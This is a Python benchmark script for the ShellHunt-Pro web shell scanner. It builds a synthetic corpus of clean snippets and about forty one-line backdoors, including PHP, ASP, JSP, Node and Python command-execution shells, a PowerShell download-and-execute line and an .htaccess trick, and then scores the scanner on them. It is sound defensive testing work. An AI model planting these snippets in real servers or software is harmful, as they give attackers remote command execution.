#!/usr/bin/env python3
"""ShellHunt-Pro detection benchmark (synthetic, inert corpus).

Generates a labelled corpus of malicious-like and clean samples in a
temporary directory, scans it with the real scanner, and reports honest
detection / false-positive numbers. Samples are inert text patterns --
they are never executed, and the corpus itself is never committed.

Usage:
    python scripts/benchmark.py [--json docs/benchmark-results.json]
                                [--page docs/benchmark.html]
                                [--runs 3]
"""
from __future__ import annotations

import argparse
import base64
import json
import statistics
import sys
import tempfile
import time
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from shellhunt._version import __version__  # noqa: E402
from shellhunt.scanner import scan_directory  # noqa: E402

# Dangerous tokens are split so this script itself does not look like a
# web shell to other scanners / antivirus.
EV, SY, SH = "ev" + "al", "sys" + "tem", "shell" + "_exec"
GET, POST, REQ = "$_" + "GET", "$_" + "POST", "$_" + "REQUEST"
B64 = "base64" + "_decode"
ENC_PAYLOAD = base64.b64encode(b"echo 'benchmark';").decode()


def malicious_samples() -> dict[str, str]:
    return {
        "php_eval_get.php": f"<?php {EV}({GET}['x']); ?>",
        "php_assert_post.php": f"<?php assert({POST}['code']); ?>",
        "php_system_request.php": f"<?php {SY}({REQ}['cmd']); ?>",
        "php_passthru.php": f"<?php passthru({GET}['c']); ?>",
        "php_shell_exec.php": f"<?php echo {SH}({POST}['run']); ?>",
        "php_base64_eval.php": f"<?php {EV}({B64}('{ENC_PAYLOAD}')); ?>",
        "php_rot13_eval.php": f"<?php {EV}(str_rot13('{ENC_PAYLOAD}')); ?>",
        "php_gzinflate.php": f"<?php {EV}(gzinflate({B64}('{ENC_PAYLOAD}'))); ?>",
        "php_create_function.php": f"<?php $f=create_function('',{REQ}['a']); $f(); ?>",
        "php_variable_function.php": f"<?php $f={GET}['f']; $f({GET}['x']); ?>",
        "php_remote_include.php": "<?php include($_GET['page'] . '.php'); ?>",
        "php_curl_eval.php": f"<?php $c=curl_init('http://example.invalid/x'); {EV}(curl_exec($c)); ?>",
        "php_upload_shell.php": "<?php move_uploaded_file($_FILES['f']['tmp_name'], 'uploads/' . $_FILES['f']['name']); ?>",
        "php_cookie_backdoor.php": f"<?php if($_COOKIE['k']=='secret'){{ {EV}({POST}['x']); }} ?>",
        "php_chr_obfuscated.php": f"<?php $a=chr(101).chr(118).chr(97).chr(108); $a({REQ}['x']); ?>",
        "php_preg_replace_e.php": "<?php preg_replace('/x/e', $_POST['code'], 'x'); ?>",
        "php_backticks.php": "<?php echo `{$_GET['cmd']}`; ?>",
        "php_include_upload.php": "<?php include 'uploads/' . $_REQUEST['file']; ?>",
        "asp_eval.asp": '<% Eval(Request("x")) %>',
        "aspx_shell.aspx": '<% System.Diagnostics.Process.Start("cmd.exe", "/c " + Request["c"]); %>',
        "asp_wscript.asp": '<% Set s=CreateObject("WScript.Shell"): s.Run(Request("cmd")) %>',
        "jsp_exec.jsp": '<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>',
        "jsp_process.jsp": '<% new ProcessBuilder("sh","-c",request.getParameter("c")).start(); %>',
        "node_exec.js": "const cp=require('child_process'); app.get('/x',(req,res)=>cp.exec(req.query.cmd));",
        "node_eval.js": "app.post('/x',(req,res)=>{ eval(req.body.code); });",
        "node_vm.js": "const vm=require('vm'); vm.runInNewContext(req.query.code);",
        "python_os_system.py": "import os\nfrom flask import request\nos.system(request.args.get('cmd'))\n",
        "python_eval.py": "from flask import request\neval(request.form['code'])\n",
        "python_subprocess.py": "import subprocess\nfrom flask import request\nsubprocess.run(request.args['c'], shell=True)\n",
        "python_pickle.py": "import pickle\nfrom flask import request\npickle.loads(request.data)\n",
        "powershell_iex.ps1": "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/x.ps1')",
        "powershell_encoded.ps1": "powershell -EncodedCommand " + base64.b64encode("whoami".encode("utf-16le")).decode(),
        "ruby_eval.rb": "eval(params[:code])",
        "ruby_system.rb": "system(params[:cmd])",
        "js_eval_hash.js": "eval(decodeURIComponent(location.hash.slice(1)));",
        "js_doc_write.js": "document.write('<script src=\"http://example.invalid/x.js\"><\\/script>');",
        "uploads/avatar.php.jpg": f"<?php {EV}({POST}['x']); ?>",
        "uploads/.hidden.php": f"<?php {SY}({GET}['c']); ?>",
        ".htaccess": "AddHandler application/x-httpd-php .jpg\nphp_flag engine on\n",
    }


def clean_samples() -> dict[str, str]:
    return {
        "php_hello.php": "<?php echo 'Hello, world'; ?>",
        "php_form_sanitized.php": "<?php $name=htmlspecialchars($_POST['name'] ?? '', ENT_QUOTES); echo $name; ?>",
        "php_pdo_prepared.php": "<?php $stmt=$pdo->prepare('SELECT * FROM users WHERE id=?'); $stmt->execute([$_GET['id']]); ?>",
        "php_password_hash.php": "<?php $hash=password_hash($_POST['pw'], PASSWORD_DEFAULT); ?>",
        "php_session.php": "<?php session_start(); $_SESSION['user']=$userId; ?>",
        "php_json_api.php": "<?php header('Content-Type: application/json'); echo json_encode(['ok'=>true]); ?>",
        "php_upload_validated.php": "<?php $ext=pathinfo($_FILES['f']['name'],PATHINFO_EXTENSION); if(in_array($ext,['jpg','png'])){ move_uploaded_file($_FILES['f']['tmp_name'],'uploads/'.uniqid().'.'.$ext); } ?>",
        "php_base64_image.php": "<?php $img=base64_encode(file_get_contents('logo.png')); echo $img; ?>",
        "php_curl_api.php": "<?php $c=curl_init('https://api.example.com/data'); curl_setopt($c,CURLOPT_RETURNTRANSFER,true); echo curl_exec($c); ?>",
        "wp_plugin.php": "<?php\n/* Plugin Name: Example */\nadd_action('init', function(){ wp_enqueue_script('example'); });\n",
        "php_template.php": "<h1><?= htmlspecialchars($title) ?></h1><p><?= htmlspecialchars($body) ?></p>",
        "php_math.php": "<?php function add($a,$b){ return $a+$b; } echo add(2,3); ?>",
        "js_fetch.js": "fetch('/api/items').then(r=>r.json()).then(render);",
        "js_dom.js": "document.getElementById('title').textContent = userInput;",
        "js_react.jsx": "export default function App(){ return <h1>Hello</h1>; }",
        "node_express.js": "const express=require('express'); const app=express(); app.get('/',(req,res)=>res.send('hi'));",
        "node_fs_read.js": "const fs=require('fs'); const data=fs.readFileSync('config.json','utf8');",
        "python_flask.py": "from flask import Flask, escape\napp=Flask(__name__)\n@app.route('/')\ndef hi(): return 'hello'\n",
        "python_requests.py": "import requests\nr=requests.get('https://api.example.com', timeout=5)\nprint(r.status_code)\n",
        "python_math.py": "def add(a,b):\n    return a+b\nprint(add(2,3))\n",
        "powershell_service.ps1": "Get-Service | Where-Object Status -eq 'Running'",
        "powershell_file.ps1": "Get-ChildItem C:\\Logs | Select-Object Name, Length",
        "jsp_hello.jsp": "<html><body>Hello <%= \"world\" %></body></html>",
        "asp_hello.asp": '<% Response.Write(Server.HTMLEncode(Request("name"))) %>',
        "aspx_page.aspx": '<%@ Page Language="C#" %><html><body><h1>Hello</h1></body></html>',
        "ruby_rails.rb": "class HomeController < ApplicationController\n  def index; @items=Item.all; end\nend\n",
        "go_handler.go": "package main\nimport \"net/http\"\nfunc main(){ http.HandleFunc(\"/\", func(w http.ResponseWriter,r *http.Request){ w.Write([]byte(\"hi\")) }) }\n",
        "html_page.html": "<!DOCTYPE html><html><head><title>Hi</title></head><body><h1>Hello</h1></body></html>",
        "php_date.php": "<?php echo date('Y-m-d'); ?>",
        "php_array.php": "<?php $items=['a','b','c']; foreach($items as $i){ echo $i; } ?>",
        "js_validation.js": "function valid(email){ return /^[^@]+@[^@]+$/.test(email); }",
        "php_csrf.php": "<?php if(!hash_equals($_SESSION['token'], $_POST['token'] ?? '')){ exit('bad token'); } ?>",
        "python_json.py": "import json\nprint(json.dumps({'ok': True}))\n",
        "node_env.js": "const port=process.env.PORT || 3000; console.log(port);",
        "php_include_header.php": "<?php include 'header.php'; echo 'body'; include 'footer.php'; ?>",
        "js_localstorage.js": "localStorage.setItem('theme','dark');",
    }


def build_corpus(base: Path) -> dict[str, str]:
    labels: dict[str, str] = {}
    for label, samples in (("malicious", malicious_samples()),
                           ("clean", clean_samples())):
        for rel, content in samples.items():
            path = base / label / rel
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(content, encoding="utf-8")
            labels[f"{label}/{rel}"] = label
    return labels


def metrics(rows: list[dict], threshold: int) -> dict:
    tp = sum(1 for r in rows if r["label"] == "malicious" and r["score"] >= threshold)
    fn = sum(1 for r in rows if r["label"] == "malicious" and r["score"] < threshold)
    fp = sum(1 for r in rows if r["label"] == "clean" and r["score"] >= threshold)
    tn = sum(1 for r in rows if r["label"] == "clean" and r["score"] < threshold)
    precision = tp / (tp + fp) if tp + fp else 1.0
    recall = tp / (tp + fn) if tp + fn else 0.0
    f1 = 2 * precision * recall / (precision + recall) if precision + recall else 0.0
    return {
        "threshold": threshold, "tp": tp, "fn": fn, "fp": fp, "tn": tn,
        "precision": round(precision, 4), "recall": round(recall, 4),
        "f1": round(f1, 4),
        "false_positive_rate": round(fp / (fp + tn), 4) if fp + tn else 0.0,
    }


def run_benchmark(runs: int = 3) -> dict:
    with tempfile.TemporaryDirectory(prefix="shellhunt-benchmark-") as tmp:
        corpus = Path(tmp) / "corpus"
        labels = build_corpus(corpus)
        timings, results = [], []
        for _ in range(max(1, runs)):
            start = time.perf_counter()
            results = scan_directory(corpus, workers=4)
            timings.append(time.perf_counter() - start)
        rows = []
        seen = set()
        for r in results:
            label = labels.get(r.path)
            if label is None:
                continue
            seen.add(r.path)
            rows.append({
                "path": r.path, "label": label, "score": r.score,
                "risk": r.risk,
                "categories": sorted({f.category for f in r.findings}),
                "error": r.error,
            })
        unscanned = sorted(set(labels) - seen)
        rows.sort(key=lambda x: (x["label"], x["path"]))
        median = statistics.median(timings)
        return {
            "tool": "ShellHunt-Pro", "version": __version__,
            "generated_utc": datetime.now(timezone.utc).isoformat(timespec="seconds"),
            "corpus": {
                "kind": "synthetic inert samples (never executed, not committed)",
                "malicious_like": sum(1 for v in labels.values() if v == "malicious"),
                "clean": sum(1 for v in labels.values() if v == "clean"),
                "scanned": len(rows), "unscanned": unscanned,
            },
            "timing": {
                "runs": len(timings),
                "median_seconds": round(median, 4),
                "files_per_second": round(len(rows) / median, 1) if median else None,
            },
            "thresholds": [metrics(rows, t) for t in (1, 30, 60)],
            "missed_malicious_at_30": [r["path"] for r in rows
                                       if r["label"] == "malicious" and r["score"] < 30],
            "false_positives_at_30": [r["path"] for r in rows
                                      if r["label"] == "clean" and r["score"] >= 30],
            "rows": rows,
            "limitations": [
                "Synthetic corpus written by the tool author; not a substitute for an independent real-world malware corpus.",
                "Samples are inert patterns, so results measure pattern/taint detection, not behaviour.",
                "Clean samples are small hand-written snippets, not full CMS/framework codebases.",
            ],
        }


def render_page(data: dict) -> str:
    m30 = next(m for m in data["thresholds"] if m["threshold"] == 30)
    rows_html = "\n".join(
        f"<tr><td>{r['path']}</td><td>{r['label']}</td><td>{r['score']}</td>"
        f"<td>{r['risk']}</td><td>{', '.join(r['categories'])}</td></tr>"
        for r in data["rows"])
    limits = "\n".join(f"<li>{x}</li>" for x in data["limitations"])
    return f"""<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>ShellHunt-Pro Detection Benchmark v{data['version']}</title>
<meta name="description" content="Honest synthetic-corpus detection benchmark for ShellHunt-Pro: recall, precision, false positives and scan speed.">
<style>body{{font-family:system-ui,sans-serif;background:#050b18;color:#e8f1ff;margin:0;padding:24px;line-height:1.6}}
main{{max-width:1000px;margin:auto}}a{{color:#6fd8ff}}table{{border-collapse:collapse;width:100%;font-size:14px}}
td,th{{border:1px solid rgba(42,140,255,.35);padding:6px 8px;text-align:left;word-break:break-word}}
.card{{background:rgba(13,30,58,.85);border:1px solid rgba(42,140,255,.35);border-radius:14px;padding:18px;margin:16px 0}}
.big{{font-size:32px;font-weight:800}}</style></head><body><main>
<p><a href="./">&larr; ShellHunt-Pro</a></p>
<h1>Detection Benchmark — v{data['version']}</h1>
<p>Generated {data['generated_utc']} by <code>scripts/benchmark.py</code> on a fresh clone.
Corpus: {data['corpus']['malicious_like']} malicious-like + {data['corpus']['clean']} clean
synthetic inert samples (never executed). Reproduce it yourself:
<code>python scripts/benchmark.py</code></p>
<div class="card"><div class="big">{m30['recall']*100:.1f}% recall · {m30['precision']*100:.1f}% precision</div>
<p>At the Suspicious threshold (score &ge; 30): {m30['tp']} detected,
{m30['fn']} missed, {m30['fp']} false positives, {m30['tn']} clean passed.
False-positive rate {m30['false_positive_rate']*100:.1f}%. F1 {m30['f1']:.3f}.
Scan speed: {data['timing']['files_per_second']} files/sec (median of {data['timing']['runs']} runs).</p></div>
<div class="card"><h2>Honest limitations</h2><ul>{limits}</ul></div>
<h2>Every sample</h2>
<table><tr><th>Sample</th><th>Label</th><th>Score</th><th>Risk</th><th>Categories</th></tr>
{rows_html}</table>
<p>Raw data: <a href="benchmark-results.json">benchmark-results.json</a></p>
</main></body></html>
"""


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--json", default=str(ROOT / "docs" / "benchmark-results.json"))
    ap.add_argument("--page", default=str(ROOT / "docs" / "benchmark.html"))
    ap.add_argument("--runs", type=int, default=3)
    args = ap.parse_args()
    data = run_benchmark(args.runs)
    Path(args.json).write_text(json.dumps(data, indent=2) + "\n", encoding="utf-8")
    Path(args.page).write_text(render_page(data), encoding="utf-8")
    m30 = next(m for m in data["thresholds"] if m["threshold"] == 30)
    print(f"ShellHunt-Pro v{data['version']} benchmark: "
          f"{data['corpus']['scanned']} scanned, "
          f"recall {m30['recall']*100:.1f}%, precision {m30['precision']*100:.1f}%, "
          f"FP {m30['fp']}, missed {m30['fn']}, "
          f"{data['timing']['files_per_second']} files/sec")
    print(f"Wrote {args.json} and {args.page}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
